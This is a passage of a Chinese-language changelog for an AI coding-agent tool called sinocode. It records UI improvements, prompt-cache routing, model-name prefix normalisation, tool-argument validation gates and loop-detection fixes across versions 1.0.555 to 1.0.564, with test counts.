3. **自管折行新增 CJK 闭合标点断点**：`。，、；：！？` 等之后可断行且标点留
   行尾（行首禁则），「URL。谢谢」里的长 URL 不再从中间硬折。
4. **键位 SHIFT 维度 + Shift+Enter 换行**：`KeyBinding` 增 `shift`（字符键忽略
   SHIFT，防 `N`/`O` 等大写别名失灵），`shift+enter` 默认绑 `InsertNewline`；
   `TerminalGuard` 推 kitty keyboard protocol 的 `DISAMBIGUATE_ESCAPE_CODES`，
   支持的终端（Windows Terminal ≥1.22 / WezTerm / kitty / Alacritty / ghostty）
   可区分 Shift+Enter 与 Enter，不支持的终端仍投递裸 Enter（行为不变）。
   Alt+Enter / Ctrl+J 仍是全平台换行键。
5. **状态可见性**：标题栏显示 git 分支（读 `.git/HEAD`，零进程派生，兼容
   worktree 与 detached HEAD）；`/find` 命中计数与 n/N 跳转位置提示。

**第三批 · 后续路线（§9.38–§9.41）**

6. **TUI 接 LLM 语义压缩**：接入 core 的 `compact_conversation_direct`（无
   `AgentLoop` 状态的 pub async 入口）；失败/无摘要静默回退原确定性压缩，
   再走 `enforce_context_ceiling`。新增 `llm_compaction_enabled` 门控，
   测试里的 `ScriptedProvider` 显式关闭（避免第二次 provider 调用吃掉脚本响应）。
7. **终端程序状态 OSC 9;4 / OSC 7501**：把 agent 状态映射到任务栏进度与终端
   标签（idle/working/blocked/error）；主循环单点 emit（按映射名去重，
   Generating↔ToolCalling 同为 working），`Drop`/panic hook/挂起外部编辑器时
   清理。序列只在 `terminal.draw` 闭包之外写，与既有 OSC52 同款安全口径。
8. **/find 交互式搜索 overlay**：`/find` 无参打开浮动搜索条，逐字实时重算
   命中、常驻 `i/N` 计数；跳转用 ↑↓ / Ctrl+n/N（让字母 n/N 可作为搜索词输入）；
   Enter 保留高亮、Esc 清除；粘贴进查询缓冲、鼠标不抢背景滚动。
   `/find <词>` 有参行为保持兼容。
9. **全屏会话树浏览器**：`/tree` 无参打开全屏树（新模块 `tui/session_tree.rs`），
   按 `parent_session_id` 构树（悬空父升级为根、防环、连接符）、type-to-search
   过滤 title/id/model、**过滤后按选中会话 id 恢复光标**（Pi 同款）、折叠/展开、
   Enter 载入；`/tree --text` 保留旧文本树。

**顺手修复**

- 外部编辑器 `suspend_terminal` / `resume_terminal` 此前漏了
  `Pop/PushKeyboardEnhancementFlags`，往返一次后 kitty 协议状态不一致、
  Shift+Enter 失效——本版补齐成对操作。

**口径纠正与剩余路线**（文档 §11「第三批复查结论」）

- 复查证实「REPL 免费获得 hooks/router」不成立：REPL 也**没有**调
  `set_router` / `set_hook_manager`，只有 GUI 接了；core 的 `circuit_breaker`
  是工具失败冷却而非 provider failover。
- **Hooks（Gate deny/modify）与 Failover 重分类为「引擎归一」**：需要 TUI 委托
  `sinocode_core::agent::AgentLoop`，不是局部插入；本版刻意不做 Observer-only
  半接线（会造成「项目 hooks 在 TUI 生效」的假象）。
- 会话树余项（消息正文索引 / fork-at-message / 分支 rename-delete / 预览面板）、
  `/find` 子串级高亮、EditorHost/StatusBar、REPL 非阻塞输入、真机投递矩阵
  继续后置。

**验证**：`cargo test -p sinocode-cli --bins` **444 通过 / 0 失败**（本批 +29 项：
syntax_highlight 17、formatter 4、keymap 3、wrap 3、chat_doc/render 3、会话树 8、
LLM 门控/OSC/find/tree 集成与快照 8）；全 workspace `--lib --bins` 全绿
（cli 444 / core 2373+69+664 / tools 381 / models 256 / plugins 92 / sandbox 37 /
evals 3）；`cargo fmt --all -- --check` 干净；clippy 新增为零（仅剩历史 6 条）；
体积棘轮 648 文件通过。

## [1.0.564] — 2026-11-08

### 重构：npm 系 shim 解析统一为共享函数

Windows 上 `npm` / `npx` / `yarn` / `pnpm` 安装的是 `.cmd` 脚本，
`CreateProcess` 只会自动补 `.exe`，直接 spawn 会报 "program not found"。
此前 MCP stdio 客户端与代码验证子进程各有一份相同的 shim 解析逻辑
（`resolve_windows_script_shim` + `stdio_program`），两处实现可能漂移。
本次将解析抽成 `sinocode_tools::process_tree::resolve_program` 公共函数，
MCP 模块删除私有副本改调共享实现，`code_validation::command_no_window`
也纳入同一路径（此前它直接 `Command::new(program)`，不经 shim 解析）。
回归测试 3（MCP shim 解析、code_validation npx 启动、process_tree 原样返回）。

## [1.0.563] — 2026-11-08

### 修复：TUI 思考内容一闪即逝（承接 1.0.562）

1.0.562 的安装包构建于思考修复入库之前（Gitee 同名附件不可替换），本版以
全新构建补发该修复：GLM 等模型的流会伴随工具调用发出 `content: ""` 空正文
增量，TUI 流收集无空串守卫、界面处理器把任何 StreamToken 当作「正文开始」
清空思考区——任务开始后的推理内容在工具调用阶段立刻消失。两层修复：流收集
源头拦截空增量；界面处理器只在非空正文 token 到达时清思考区。回归测试 2。

1.0.562 的完整内容见其段落（内置编目 Playwright/Tavily 一键安装 + 插件密钥
元数据 + Windows 内置 MCP 启动修复）。

## [1.0.562] — 2026-11-08

### 内置编目：Playwright 浏览器自动化 / Tavily 联网搜索

设置 → 插件 → 官方插件新增两个一键安装条目。安装只生成按需 MCP 声明
（`x-sinocode-on-demand`）与包内 SKILL.md，模型加载对应技能时才懒连接：

- **Playwright**：`npx -y @playwright/mcp@latest`，用真实 Chromium 完成需要
  JS 渲染的导航 / 点击 / 填表 / 截图；首次启动由 npx 拉包并下载浏览器内核。
- **Tavily**：`npx -y tavily-mcp@latest`，API Key 必填；默认注入
  `TAVILY_BASE_URL=https://api.tavily.cn`（与手工添加 MCP 的国内镜像一致）。

### 插件密钥元数据通用化

参数新增 `secret_pointer` / `secret_prefix`：密钥在 `mcp/servers.json` 中的存放
位置由条目声明（HTTP `headers/Authorization` 或 stdio `env/*`）。重装时按指针
保留旧值，设置页按同一指针回显“是否已设置”（值不回传前端）。`install_builtin`
改为先保留旧密钥再做必填校验，修复 Tavily 这类必填密钥留空重装被误判缺失。

### 修复

- **Windows 上内置 MCP 无法启动**：`npm` / `npx` / `yarn` / `pnpm` 安装的是
  `.cmd` 脚本，`CreateProcess` 只会自动补 `.exe`，`Command::new("npx")` 直接报
  program not found（本机实测 `npx` 失败、`npx.cmd` 成功）。stdio spawn 前按
  PATH 解析到 `.cmd` 完整路径。
- **Playwright 浏览器内核路径**：不再写
  `PLAYWRIGHT_BROWSERS_PATH=~/.cache/ms-playwright`。Playwright 不展开 `~`，
  相对路径会落到子进程 cwd（装机目录通常不可写），改回各平台默认缓存目录。

### 验证（发布前质量门）

- `cargo clippy --workspace --all-targets`：0 error
- `cargo test --workspace --lib --bins`：4,270 passed / 0 failed
- GUI `npm run build`（tsc + vite）通过；`npm test` 463 passed / 1 skipped
- 文件体积棘轮通过

> ⚠️ **安装包说明**：本版本号先被上面的目录功能发布占用（安装包构建于
> 思考修复入库之前，且 Gitee 同名附件不可替换）——**v1.0.562 的安装包
> 不含下述思考修复**。该修复随 [1.0.563] 全新构建发布，请直接升级。

### 修复：TUI 思考内容一闪即逝（「一上来全是工具调用，思考显示不出来」）

GLM 等模型的流会伴随工具调用发出 `content: ""` **空正文增量**（协议形状，
零信息量）。TUI 的流收集对 `delta.content` 无空串守卫，每个空串都转发成
`StreamToken` 事件；而界面处理器把任何 StreamToken 都当作「正文开始」清空
思考区——纯思考阶段刚显示的推理内容在工具调用阶段立刻消失，用户看到的全是
工具卡片。

两层修复：①流收集源头拦截空增量（不发零信息量事件）；②界面处理器只在
**非空**正文 token 到达时清思考区（网关透传空串的防御）。新增回归测试 2
（处理器语义 + 模拟 GLM 三块流的源头守卫）。

## [1.0.561] — 2026-11-08

### 输入缓存（prompt cache）命中率专项

同会话逐轮请求的前缀高度重合，此前却没有任何机制把请求路由到同一缓存区，
也没有任何命中率观测手段。本版三项改进：

- **会话稳定缓存路由键**：`ChatRequest.prompt_cache_key` 携带每会话唯一的
  稳定键，GUI/REPL/TUI/Server 四前端全部接线（AgentLoop 三处推理请求 +
  流中断续传重建请求；TUI 每实例稳定键；Server 用 session_id）。OpenAI
  协议发 `prompt_cache_key`、Anthropic 协议发 `metadata.user_id`——相同键
  的请求被路由到同一缓存区，前缀复用率随之提升。
- **三档门控（对标 Pi promptCacheKeyMode）**：`auto`（缺省，仅官方
  openai.com 域发送——GLM/DeepSeek 等 OpenAI 兼容网关对未知字段的处理
  不可控，不盲发）/ `enabled`（有键就发，转发代理受益）/ `disabled`。
  经 `ProviderConfig.extra["prompt_cache_key_mode"]` 配置；键优先级为
  请求级 > 配置级。
- **逐请求命中率日志**：`target=cache` 的 INFO 日志记录每次请求的
  prompt / cache_read / cache_creation 与账单口径命中率（流式与非流式
  双路径覆盖），后续调优有基线可查（`grep cache ~/.sinocode/logs/…`）。
- **压缩摘要请求隔离**：`compact_with_llm` 的摘要请求显式不带会话缓存
  路由键——一次性摘要调用不应污染会话缓存区。

配套：openai 门控单测 6 断言；models/core/cli/server 四 crate 3180 项
测试全绿。

## [1.0.560] — 2026-11-08

### TUI：思考行显示本轮耗时 / token / 阶段

生成中的「🧠 思考中」行现在实时显示本轮已用时、累计 token 与当前阶段
（工具调用/读文件等）；一轮结束后在原地**定格为本轮摘要**（耗时 + token +
做了什么），不再消失——多轮任务里每轮花了多少一目了然。渲染快照与状态
测试同步覆盖（+147 行测试）。

另含 v1.0.559 发布窗口内落库的 Diff 色条配色调整（`2f809284`：深绿/深红底
统一白字，对比度更好，随 559 发出但 CHANGELOG 未述，此处补记）。

## [1.0.559] — 2026-11-07

本版四组交互改进 + 一个进度条修复，全部来自同日两个会话的实测反馈。

### TUI：Home/End 语义按惯例修正

`Home`/`End` 现在作用于**输入框当前逻辑行**的行首/行尾（多行输入按 `
` 分行，
落点带粘贴占位符感知）；`Ctrl+Home`/`Ctrl+End` 回到聊天记录最开头/最新一行，
且普通态与编辑态都可用（此前的 `Home`/`End` 滚动语义让位）。快捷键提示条同步。

### TUI：`/` 行首自动弹出命令菜单

输入 `/` 作为整行第一个字符即弹出斜杠命令下拉（默认选中第 1 项，继续输入实时
过滤，Enter 应用并放行发送——Claude Code 同款）；行中间的 `/`（如 `src/main`）
不触发。

### REPL：斜杠命令前缀补全

输入 `/` 或命令前缀时行内 ghost 提示首个匹配命令的剩余部分（暗灰色，与正文
区分）；回车时若仍是命令前缀（`/h`）直接按首项匹配执行，与 TUI 下拉语义一致；
精确命令（`/help`）、带参数行、普通输入原样提交。

### core：「继续」续跑轮保留任务计划

发「继续/continue/go on」不再清空 todo 计划——此前清空导致前端进度条收不到
清空事件、收尾补发被跳过，进度条永远停在旧数字（实证：6 步计划做到第 2 步，
续跑完成后仍显示 1/6）。真正的「新任务」仍清空计划并显式通知前端，不留僵尸
进度条。

### GUI：布局偏好持久化

文件树显隐/宽度、AI 面板宽度、终端高度落 localStorage，下次启动恢复（越界值
钳制、坏 JSON 宽容降级，绝不阻断启动）。唯一例外：AI 面板的折叠状态**不恢复**
——每次打开 APP 都展开 AI 面板。另将思考块字号调大一号（text-xs → text-sm）。

## [1.0.558] — 2026-11-07

本版以 Pi（`d:/Develop/Pi`，v1.5.0）对标批次（§9.27–§9.32，见
`docs/pi-benchmark-deep-dive-2026-10-24.md`）为主线，混合同日另一会话的三项
TUI/核心改进。

### TUI 补全面：候选下拉 + `@` 附件触发（§9.27）

Tab 补全从「盲循环」升级为 Pi autocomplete SelectList 形态：候选以下拉列表画在
输入框上方（最多 5 行、反色选中、行尾 `(n/total)` 滚动指示、超出滚动窗口对准
选中项）；输入 `@`（token 起始处）自动打开递归附件搜索——相对路径整体子序列匹配
（`@src/ma` 命中 `src/main.rs`），跳过 `.git`/`node_modules`/`target` 等黑名单，
深度/候选/遍历节点三重封顶；菜单打开期间 ↑↓ 移高亮、Enter 应用（斜杠命令应用后
直接放行发送，Pi fall-through 同款）、Esc 关闭、可打印字符实时过滤；斜杠命令候选
右列描述与 `/help` 同源（`slash_catalog` 单一事实源）。

### TUI 审批条：`[c]` 命令级细授权（§9.28）

「始终允许」此前只有工具名级一档（放开该工具之后所有非危险命令）。新增 `[c] 仅
这条命令`：把当前审批显示的命令写成 `run_command(git status)` 形态的 specifier
规则落 `permissions.json`，只放开**这一条命令**，其它命令照常审批；授权范围
（完整规则原文）单独成行展示，亮键必须亮范围。可用性与 `[s]` 同门——allow 规则
解不开的拒绝（危险命令/沙箱外/受保护文件/deny），specifier 同样解不开，按键不亮。
审批条键行折行改为段级原子：`[n]/Esc` 等键元不再被折行拆成两截。

### 外部编辑器（Ctrl+G）收口（§9.29）

写入临时文件前先展开粘贴折叠占位符（此前 `[粘贴 N 行]` 的私用区标记会原样落盘，
编辑器里是乱码字符）；`$VISUAL`/`$EDITOR` 支持带参数（`code -w` 此前整串当程序名
必然启动失败）；读回文本统一归一——剥 UTF-8 BOM、CRLF/孤立 CR 归一成 LF、剥一个
尾换行（Windows 记事本落盘形态不再污染输入）。

### 路径白名单撤销入口（§9.30）

`[p]` 授权写进的项目内 `path_allowlist.json` 此前只有授权没有撤销。新增
`/permissions paths`（列表）与 `/permissions paths remove <模式>`（撤销，就地落盘）；
撤销按归一化形态语义匹配——盘符大小写、分隔符风格不同也能撤掉。REPL 与 TUI 共用
同一处理器。

### 生成中思考动画 + Ctrl+O 全量 Diff（同日另一会话）

模型推理期间（尤其不发 thinking token 的网关）界面不再静止：主循环按 80ms 推进
帧号，「🧠 思考中 ⠋」braille spinner 转起来（生成中首行为思考动画行，脉冲标记
`●` 让位其后）；`Ctrl+O` 在卡片折叠/展开之外新增当前聚焦 diff 的全量视图切换，
diff 状态纳入对话缓存签名（切换即重建，不再渲染截断旧行）。

### 核心与工具面（同日另一会话 + §9.31/§9.32）

- **Goal Gate 拦截未补回的失败改动**：新增失败改动账本与规则 3.6——工具改文件
  失败但执行器声称完成时，把未补回的改动记入账本，Goal Gate 在收尾轮拦回循环补
  偿，按轮次结账。
- **模型错误穿 source 链**（§9.31）：连接类错误（reqwest）的 Display 沿错误链
  下探最多 5 层，`connect ECONNREFUSED 127.0.0.1:8080` 这类根因直接进文案——
  此前只显示「error sending request for url (…)」等于什么都没说。
- **search_files 恰达上限不再误报截断**（§9.32）：fallback 路径多探测 1 条才
  定谳，恰好收集满 5000 条不再提示「may be truncated」；真超限时改确定性措辞
  「5000+ matches (limit 5000, 已截断)」。

### 修复：任务总结闭标签变体裸显（`<summary-end>` 暴露在 TUI）

用户报告：任务完成后对话区出现字面 `<summary-end>`。根因是两层叠加——①核心清洗
入口的总结标签方言归一只认下划线变体，模型把闭标签写成**缺 `/` 的开标签形态**
（`<summary-end>`）时原样入史，且「未闭合兜底」还会再补一个规范闭标签，残缺行与
规范行并存；②TUI 渲染层的隐藏集只认 `<summary-start>`/`</summary-end>` 两种
精确行。修复：方言归一补齐缺 `/` 变体（连字符与下划线、含缺 `>` 的残缺形态，
折成规范闭标签后由既有「保护首个、剥其余」逻辑接管）；TUI 隐藏集覆盖全部变体
（同时救旧历史回放与流式半程——清洗只发生在写历史时）。新增 3 项测试。

### 测试与文档

新增约 30 项单测（补全模块 6、审批 specifier 3、外部编辑器归一 1、白名单撤销 1、
错误链 1、grep 截断 2、渲染快照与按键行为若干）；`pulse_marker` 渲染测试同步
钉住 spinner 新行为。对标报告新增 §9.27–§9.32 六节实施状态，§11 后置清单收窄。

## [1.0.557] — 2026-11-07

本版两项修复，同源于 2026-11-07 05:24 的本机会话（`session_202611070523255880000`，
网关 `magpie/workbuddy-ai/hy4free`）：

### 修复一：非流式回退路径的思考内容不进前端（「只有工具调用标签、没有思考」）

**取证**：该会话全部 assistant 消息 `content` 均为 `"\n\n"`（2 字符），思考全在
`reasoning_content`（105–3,124 字符）；`.json` 事件流中 **Thinking 事件为 0 条**，
而 `should_persist()` 并不过滤 Thinking。原因：网关不支持流式，每轮都走非流式回退
（`try_stream_inference` 的 `provider.chat` 兜底 / `try_route_non_stream_inference`），
这两条路径只把 reasoning 写进 `last_inference_reasoning`（甚至 `try_stream_inference`
回退连持久化都没有），从不发 `AgentStreamEvent::Thinking`——前端实时视图只靠
Thinking 事件累加渲染，于是整轮思考在界面上消失，用户看到的全是工具调用标签。

**修复**：两条非流式回退路径在拿到完整响应后，与 `collect_stream` 的末尾兜底同口径
处理思考——`ThinkingBlock` 优先（随 Anthropic 签名一起持久化），其次
`message.reasoning_content`；设置 `last_inference_*` 后补发一条整块 `Thinking` 事件
（GUI 端有 100ms 合并限流，不会洪泛 IPC）。顺带修掉 `try_route_non_stream_inference`
不复位 `last_inference_had_thinking` 的残留 true（无思考轮次会误导 provider 守门
判定）。

### 修复二：`magpie/magpie/` 双前缀坏数据自我认领、wire 名反复横跳

**取证**：会话中「🕒 模型已切换」提示每轮交替刷屏，且 `InferenceComplete.model_name`
显示**发出去的 wire 名本身就是双前缀**——先在
`magpie/workbuddy-ai/hy4free` ↔ `magpie/magpie/workbuddy-ai/hy4free` 之间横跳，
后持续 50+ 轮 `magpie/magpie/auto/hy4free`。本机配置实锤：magpie 提供商目录真名是
`auto/hy4free`、`agnes/agnes-3.0-flash` 这类**自带斜杠但不带 `magpie/` 前缀**的形态，
而 `ProviderEntry.model` 与 `general.default_model` 存的是
`magpie/magpie/auto/hy4free`——历史版本把 `provider/` 限定值再包一层提供商前缀
写进了配置。

**根因链**：坏值整串不在目录里，但 `is_model_available` 的「default_model 恒可用」
条款（R14-FIX-003）让它**自我认领**——`route()` 第 1/2 轮直接把坏值当认领结果返回，
坏值成为 wire 名；provider 故障兜底时又与剥好前缀的选定名交替，切换提示每轮刷屏。

**修复（三层）**：

1. **构建期归一（主修复）**：新增
   `sinocode-core::provider_config::normalize_entry_model(提供商名, 模型值, 目录)`——
   模型值整串在目录 → 原样（保住 0.5折 `magpie/dots3/…` 自样式前缀即模型身份的
   v1.0.536 合法形态）；否则逐层剥本提供商名前缀（可多层），剥到目录成员为止；
   剥穿仍不在目录 → 原样（保持不可用语义）。`create_provider_from_entry` 入口对
   `entry.model` 归一一次（9 处下游赋值全量治愈）；GUI `rebuild_router` 的条目清洗
   与 core 同口径（两条构造路径行为一致）。
2. **router 兜底点专用归一**：新增
   `ModelRouter::normalize_provider_default_model`——不能复用入值归一，否则
   default_model 恒可用条款让坏值自我认领、归一被短路；直接比对静态目录 ∪ 动态
   缓存。流式多提供商兜底、`fallback_to_default_provider`、`chat_with_model` 默认
   兜底三处统一接入，`RouteInfo.actual_model` 记归一后的名字。
3. **入值自愈**：`find_provider_for_model` 末轮新增第四轮——整串无人认领的模型值
   归一到目录真名后按第零轮同口径认领（优先原前缀归属提供商、尊重冷却）； 
   `is_model_known` 尾部同样自愈（子代理模型校验与运行时故障恢复不再拒认）；
   `api_model_name` 委托同一归一（可剥多层、认领优先）。

### 质量门

- 新增回归用例 6 例：`normalize_entry_model_heals_doubled_prefix`（含自样式前缀
  不误剥）、`test_api_model_name_strips_multi_layer_doubled_prefix`、
  `test_route_heals_doubled_provider_prefix`、`test_is_model_known_heals_doubled_prefix`、
  `test_default_fallback_normalizes_doubled_default_model`（钉住
  `RouteInfo.actual_model` 记归一名）。

---

## [1.0.556] — 2026-11-07

本版有两项修复：**非流式回退路径空参拦截**（下节），以及**子代理直接调用入口的
`provider/` 前缀路由**（见「追加修复」节）。先说第一项：2026-11-06 23:32 的本机安装版
1.0.555 会话（`session_202611062313529260001`）中，模型连续 6 次调用 `write_file`、
arguments 均为空对象 `{}`，全部直达执行器，每次只被 `"content" is a required property`
这一症状级错误挡回；模型 reasoning 三次写下「我每次调用都没传 content…这次认真写」随后又发 `{}`。

### 根因

1.0.555 的参数完整性闸门只内联在流式路径 `collect_stream` 收尾。但该会话的网关
（`magpie/zcode/GLM-5.3-Flash`）走了**非流式回退**——会话全程没有 `Thinking` 事件、
`completion_tokens` 高达 1,690 而可见输出仅 61 字符，说明推理是整段返回的。`step_infer`
共有三条收口：流式、`try_stream_inference` 的非流式回退、以及路由流式超时后的
`try_route_non_stream_inference`——后两条完全绕过闸门，空参 `{}` 原样进入执行器。

### 修复

- **参数完整性闸门前移到 `step_decide`（三条推理路径的唯一汇聚点）**：在
  `filter_truncated_tool_calls` 之后、执行之前，逐调用检查 arguments 是否缺少
  registry 原始 schema 声明的**业务必填字段**（剔除框架注入的 `intent`）。缺参的调用
  补一条配对的失败回执（含缺失字段名与可操作指引）并从执行列表剔除；同批其余合法
  调用照常执行，只有全部被剔除才回到 BuildingPrompt。这比 1.0.555 的整批失败化
  更精细——不会因一条坏调用作废同批完好的调用。

### 设计取舍

- **为什么不放在 `collect_stream`**：三条路径中只有流式会经过它；放 `step_decide`
  才能覆盖全部。流式原有的截断判据（`check_finished_tool_arguments` 返回 Err +
  finish_reason=length）保持不变，二者互补。
- **为什么不抓「非空但缺必填字段」**：`write_file` 兼容 `new_str`/`text` 等别名
  （`normalize_write_file_args`），在 agent 层提前判死会制造新的误伤。空对象
  `{}` / `null` / 空串则**不可能是合法调用**（模型至少会给出一个键），可安全拦截。
- **事件配对**：拦截路径同时发送 `ToolCallStarted` + `ToolCallFinished(success=false)`
  配对事件，遵守 v1.0.384 的「前端卡片不转圈」契约。

### 追加修复（子代理直接调用入口的 `provider/` 前缀路由）

1.0.555 续批里我在子代理推理入口加了「原值无人认领才剥前缀」的守卫，并在发布说明
留了一句「彻底修法在路由层复用 `explicit_provider_prefix`，会波及父会话链路，另批
处理」。本次复查，两句话都不成立：

- **父会话不受影响**：父链路走 `route()` → `find_provider_for_model()`（认前缀、
  返回剥前缀的真名），随后 `request.model` 被改写成这个真名。`chat_stream_for_model`
  / `chat_for_model` 的生产调用方只有 `subagent/impl_loop.rs`，在路由层补齐波及不到
  父会话——「会波及父会话链路」是我当时的误判。
- **守卫确实漏判，缺陷真实存在**：它要求「原值无人认领」，但有两种形态原值是被
  「认领」的，守卫因此不触发、带前缀的名字原样发出：① 提供商 `available_models`
  为空时认领一切（`provider/transport.rs` 的 `is_model_available` 默认实现）；
  ② 整串被另一个提供商登记进自己的目录（v1.0.536 为父会话修掉的「配置污染」同款，
  当时只改了 `find_provider_for_model`，没改这两条直接调用入口）。此外原值无人
  认领时，`chat_stream_for_model` 会落进「遍历所有提供商的 `default_model`」兜底链，
  用户所选模型被静默换成别的模型。网关侧 A/B 实测前缀形态是硬 404
  （`magpie/auto/hy4free` → 404、`auto/hy4free` → 200）。以上四种形态各由一条
  新用例复现（修复前红），见下。

修法：前缀解释下沉到路由层。新增 `ModelRouter::resolve_direct_call_target` 复用
`find_provider_for_model`，`chat_stream_for_model` / `chat_for_model` 在入口调用它：
确实剥掉了**已注册提供商自己的**前缀时改写请求体，并把该提供商置于候选首位（其余
认领裸名的提供商仍留在链里做故障转移）；否则原样发送。`chat_with_model` 保持
v1.0.536 口径不动——它由 `route()` 喂已剥前缀的真名，在这里再做二次解释会被同名
提供商劫持。子代理入口不再自己判路由，改用 `effective_wire_model` 把响应标签与
用量账本里的模型名对齐成真正发出去的那个值。

新增 `router::direct_call_prefix_tests` 5 例（修复前 4 红 1 绿）把三条前缀语义和两
条链路钉住：显式前缀优先于「整串被污染提供商认领」、人工添加的 `magpie/dots3/…`
式模型名只剥归属提供商前缀、`available_models` 为空时照样剥前缀、非流式回退同样
剥前缀、openrouter 的 `deepseek/deepseek-chat` 原样送达。

### 质量门

- `cargo test --workspace --lib --bins`：**4,213 passed / 0 failed**（4,208 +
  追加修复新增的 5 例前缀路由用例）；`cargo clippy --workspace --all-targets`：0 error。
- 新增回归用例钉住 registry schema 判据（write_file→content、
  run_subagents_parallel→tasks、run_command→command 必填；
  list_directory/read_file/search_files/search_tools 允许空参）。
- 既有用例 `test_run_tool_call_invalid_json_pairs_finished` 继续通过：`read_file`
  的 arguments 非法串在 repair 后为 `{}`，但 read_file 的 required 为空，不会被
  本闸门拦截，仍走原有执行失败路径并保持事件配对。
- 追加修复的门禁：`cargo test -p sinocode-core -p sinocode-models` 0 failed；
  `cargo clippy -p sinocode-models -p sinocode-core --all-targets` 0 诊断；改动的
  3 个文件分别 `rustfmt --edition 2021 --check` 通过；文件体积棘轮通过（router.rs
  仍在阈值内）。5 例新用例在修复前实测 4 红 1 绿，修复后全绿。

---

## [1.0.555] — 2026-11-06

本版是**会话工具失败根因修复批次**：对 2026-11-06 三个最新 GUI 会话逐条取证
（`session_202611060915358590001` 29 次失败、`session_202611061728143360000`、
`session_202611060100134580000`），把其中反复出现、可归因到框架自身的 4 类失败修掉。
模型幻觉类失败（路径拼错 `crats`、凭序号猜 `explore-4`、读不存在的文件）工具已自带
相似路径纠错与正确形态提示，一轮即可自愈，未改代码。取证以 `.jsonl`（模型实际收到的
tool_result）与 `.json` 事件交叉核对，避免把事件展示层的截断文案当成模型侧口径。

### 修复

- **延迟工具参数整段丢失仍被执行（高危，主因）**：`write_file` /
  `run_subagents_parallel` 是 v1.0.440 起停在 registry 延迟池的工具，不进模型每轮可见
  清单 `self.tools`。1.0.547 的流式参数闸门用 `tool_accepts_parameters` 判「该工具本应
  带参数」时只查 `self.tools`，对它们恒返回 false；而参数在流式传输中整段丢失、被历史
  清洗归一成合法空对象 `{}` 时，闸门只判「JSON 文本是否原样完整」也放行。于是空参数
  一路走到执行器，只报「缺少 tasks / content」这类症状错误，模型据此原样重发同一组坏
  参数（实测 `run_subagents_parallel` 连发 14 次、`write_file` 空参反复重发）。修复：
  `collect_stream` 一律取 registry 原始 schema（覆盖活跃表、延迟池与 MCP 目录），
  按「缺失的**业务**必填字段」判定参数丢失，同时覆盖 `{}` 与 `{"intent":...}` 这类
  非空缺参形态；整批失败化的回执改为中性归因，同时说明「可能被截断，也可能漏填」并
  要求补齐必填字段后重发，不再硬断言「不是你漏传了参数」。
  **不能用 `self.tools` 的 schema 判 `required`**：`tool_to_definition` 会给所有活跃
  工具无条件注入 `intent` 进 `required`，那样会让 `read_file` / `search_files` /
  `list_directory` 的合法 `{}` 调用恒被误判；判定必须剔除 `intent`。

- **`edit_file` 的 `edits` 被二次序列化成 JSON 字符串（中）**：实测 2 次把
  `"edits": "[{\"old_str\":...}]"` 传给工具，JSON Schema 在解析函数之前就报
  `/edits: "..." is not of type "array"`，模型看不懂裸校验文案便反复重发。新增
  `normalize_edit_file_args`，在 schema 校验前把能解析成数组的字符串拆包（与
  `normalize_write_file_args` / `run_subagents_parallel` 的 tasks 容错同口径）；
  解析层同步容错并给出精确形态提示，真正畸形的值仍交回 schema 原样报错。

- **Doom Loop 误杀框架自己引导的后台状态轮询（中）**：`run_command(run_in_background)`
  回执明确写「查看进度: read_file 读日志（实时追加）」，模型照做却被 Doom Loop 第 3 次
  硬拒——这类轮询间隔常为 4~9 秒、日志短时间无新行，既够不到既有 10 秒「主动间隔」
  阈值也没有「输出变化」指纹。实测同一形态在两个会话里连拒 10 次。新增第三个「有进展」
  信号，但**只豁免确实引用该后台进程日志路径或 PID 的只读/状态查询工具**：写入类工具
  与无关循环仍按原阈值拦截，避免「任意后台进程存活」把整场会话的死循环闸门关掉。
  配套两处加固：`check_doom_loop` 每次顺带 `try_wait` 刷新 `finished`（否则进程退出后
  豁免可能永久残留），`run_in_background` 结果带上 `background_id` 以复用 60s 看护。

- **上下文压缩摘要列出失效取回 id（中）**：第 2 层折叠摘要把「参数 `{}`、从未真正派发」
  的失败调用 id 当作可用取回键写进摘要，模型照抄 `read_tool_result` 必然报「本会话从未
  以该 id 保留过任何内容」。改为只列 `tool_result_store` 里以 `call_id` 真实存在的条目；
  全部失效时改走「字面量查最近批次」兜底，不再给出误导性清单。

### 复核修正（发布前独立审查）

- 独立只读审查发现初版修复引入 3 处回归并已逐一修正：① 用 `self.tools` 判 `required`
  会被框架注入的 `intent` 污染，改为取 registry 原始 schema 并剔除 `intent`；
  ② Doom Loop 的后台豁免过宽（全局信号、连写入类死循环一起放行），收窄为只读且参数
  关联后台进程；③ 折叠摘要的 `get_batch(tc.id)` 是死分支（批次表以 batch UUID 为键），
  移除，并把测试里的全局 `clear_results_and_history()` 改为唯一 id，消除并行 flaky。
- 回执文案同步改为中性归因：模型确实可能漏填 `tasks`，旧文案硬断言「不是你漏传了参数」
  并劝「拆小重发」会把它推回同一个 `{}`。

### 续批修复（子代理账本、并发判定与用量核算）

同一取证的后续 6 项，落在子代理与用量核算侧：

- **批墙钟中止占位符谎报「同批 N 个已完成…已保留」（中）**：占位符在同一个循环里边
  插入边读 `collected.len()`，被中止的任务把自己也算成「已完成」，返回失败结果的 worker
  同样计入——0 成功时仍能印出「同批 3 个已完成…已保留」，属于主动误导主代理。口径改为
  在插占位符**之前**取，分开报「已收口 N（成功/失败）、其余 M 被中止」，并明确「被中止
  任务的账本随其 future 一起丢弃，本结果中的 0 不代表真实用量」。文案抽成纯函数
  `wall_abort_message` 以便自测。
- **限流证据翻倍、并发收缩快一倍（中）**：批次尾部按错误文案关键词再数一遍
  `note_inference_timeout()`，而 worker 的派生 manager 与本批共享同一个
  `inference_timeouts`（spawn 前那次 clone），循环内每次超时已经计过一次。于是 4 个
  worker 超时会被记成 +8，而 `RATE_LIMIT_STREAK` 的口径是「连续 N 次」，降档提前一半
  发生。删除批级重数，关键词扫描只保留用于日志与「干净批次清零」。
- **Fork 模式中断路径仍丢账本（中）**：`run_agent_loop_fork` 的失败分支把 worker 回传的
  结果对象整个扔掉、只留错误文案，父侧只能收口成「0 轮 / 0 token」，与 1.0.554 修掉的
  Inline 属同一类。改为返回 `Ok(SubagentRunOutcome { abort_reason })` 并复用抽出的
  `fork_token_split`——1.0.554 那句「Fork 与 Inline 两条路径共用」自此才真正成立。
- **子代理推理入口缺模型前缀归一化（高危）**：`chat_stream_for_model` 按整串匹配提供商，
  带 `provider/` 前缀的保存值无人认领时会落到「遍历全部 provider 各取其 default_model」
  的兜底，模型名被静默调包（与既往 401 事故同形态）。现在仅在「原值无提供商认领、剥
  `provider/` 前缀后有提供商认领」时换成裸名：实测 `magpie/auto/hy4free` → 404、
  `auto/hy4free` → 200。今天本来能跑通的请求一律不改。
